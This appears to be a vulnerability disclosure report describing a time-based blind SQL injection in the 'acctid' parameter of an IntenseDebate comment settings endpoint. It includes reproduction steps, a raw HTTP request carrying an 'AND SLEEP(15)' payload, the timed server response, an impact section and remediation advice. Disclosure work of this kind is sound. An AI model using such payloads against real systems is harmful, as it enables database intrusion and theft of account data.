## Title
IntenseDebate - Time-Based Blind SQL Injection in Comment Settings (`acctid` GET Parameter)

## Description
**Affected URL:** https://moderation.pwnedbox.site/index.php?opt=3&acctid=419523

A Time-Based Blind SQL Injection vulnerability exists in the integer `acctid` GET parameter of the comment replacement settings endpoint (`changeReplaceOpt`) on `moderation.pwnedbox.site`. When a user updates comment options (`opt`), the backend interpolates the unquoted `acctid` parameter directly into a database query without parameterization or strict integer casting. By appending a boolean SQL timing payload (`419523%20AND%20SLEEP(15)`), an attacker forces the database server to pause execution for 15 seconds, delaying the HTTP response to `15,273` milliseconds and confirming arbitrary SQL execution.

## Steps to Reproduce
1. Log in to `https://moderation.pwnedbox.site/` (`fuzzme`, Account ID `419523`) and navigate to **Settings > Comment Options**.
2. Change the **Option (opt)** dropdown (e.g., `3 — Do not replace`), click **Save**, and intercept the resulting `GET /index.php?opt=3&acctid=419523` request in Burp Suite.
3. Send the captured request to Burp Repeater and append `%20AND%20SLEEP(15)` to the `acctid` parameter (`GET /index.php?opt=3&acctid=419523%20AND%20SLEEP(15) HTTP/2`).
4. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server takes `15,273 millis` (`~15.3` seconds) to return the `HTTP/2 200 OK` JSON response, confirming arbitrary SQL execution on the backend database.

## POC (Proof of Concept)
**Target Endpoint:** `https://moderation.pwnedbox.site/index.php?opt=3&acctid=419523`

**Time-Based Blind SQLi HTTP Request:**
```http
GET /index.php?opt=3&acctid=419523%20AND%20SLEEP(15) HTTP/2
Host: moderation.pwnedbox.site
Accept: */*
Referer: [https://moderation.pwnedbox.site/](https://moderation.pwnedbox.site/)
```

**HTTP Response & Timing Confirmation:**
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Powered-By: IntenseDebate/3.1
Content-Length: 45

{
    "success": false,
    "error": "Account not found"
}
```
*(Total response time: `15,273` milliseconds)*

**Visual Evidence:**
- IntenseDebate **Comment Settings — changeReplaceOpt** dashboard (`moderation.pwnedbox.site`) showing Account ID `419523` (`fuzzme`). Burp Suite Repeater executing `GET /index.php?opt=3&acctid=419523%20AND%20SLEEP(15)` and recording a `15,273 millis` (`15.3s`) response delay.
  <img width="1887" height="972" alt="image" src="https://github.com/user-attachments/assets/20169f49-de41-4b8b-9f2c-33f9f397fc98" />


## Impact
Because untrusted numeric input in the `acctid` parameter is concatenated directly into backend SQL queries without parameterization or authorization checks:
- **Unauthorized Database Exfiltration:** Attackers can systematically extract all data from the backend database—including user credentials, API keys, session tokens, email addresses, and private comment moderation records—using boolean-based or time-based blind SQL injection techniques.
- **Cross-Account Settings Tampering (IDOR + SQLi):** Because `acctid` is supplied directly by the client without session ownership verification, attackers can also modify comment settings for arbitrary accounts or alter database records.

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor the `changeReplaceOpt` handler on `/index.php` (as well as `/js/commentAction/`) to use prepared statements with bound integer parameters (`mysqli_stmt_bind_param($stmt, "ii", $opt, $acctid)`) rather than concatenating `$_GET['acctid']` directly into the SQL query string.
2. **Enforce Strict Integer Type Casting & Session Authorization:** Validate `acctid` with `filter_input(INPUT_GET, 'acctid', FILTER_VALIDATE_INT)` and bind the operation strictly to the authenticated user's session account ID on the server rather than trusting a client-supplied `acctid` parameter.
